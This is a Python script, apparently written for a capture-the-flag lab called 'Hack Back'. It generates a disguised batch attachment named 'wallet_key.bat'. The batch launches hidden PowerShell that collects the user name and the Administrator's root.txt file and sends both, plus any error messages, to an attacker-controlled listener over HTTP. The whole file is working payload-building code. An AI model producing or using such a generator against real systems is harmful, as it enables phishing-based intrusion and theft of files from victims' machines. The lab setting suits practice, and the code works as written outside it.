#!/usr/bin/env python3
"""Build a batch attachment for the temporary Hack Back lab VM."""

import argparse
import ipaddress
from pathlib import Path


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("vpn_ip", help="IP address of your VPN listener")
    parser.add_argument("--port", type=int, default=18086)
    parser.add_argument("--path", default=r"C:\Users\Administrator\Desktop\root.txt")
    parser.add_argument("--output", type=Path, default=Path("wallet_key.bat"))
    parser.add_argument("--probe", action="store_true", help="Report only whoami first")
    args = parser.parse_args()

    ipaddress.IPv4Address(args.vpn_ip)
    if not 1 <= args.port <= 65535:
        parser.error("port must be between 1 and 65535")

    if args.probe:
        value = "(whoami)"
    else:
        escaped_path = args.path.replace("'", "''")
        value = f"(whoami)+'|'+(Get-Content '{escaped_path}' -Raw).Trim()"

    base = f"http://{args.vpn_ip}:{args.port}"
    command = (
        f"try {{ $v={value}; $u='{base}/flag?x='+[uri]::EscapeDataString($v); "
        f"(New-Object Net.WebClient).DownloadString($u) | Out-Null }} "
        f"catch {{ $e=[uri]::EscapeDataString($_.Exception.Message); "
        f"(New-Object Net.WebClient).DownloadString('{base}/error?x='+$e) | Out-Null }}"
    )
    args.output.write_text(
        f'@echo off\r\npowershell.exe -NoProfile -WindowStyle Hidden -Command "{command}"\r\n',
        encoding="ascii",
        newline="",
    )
    print(args.output)


if __name__ == "__main__":
    main()
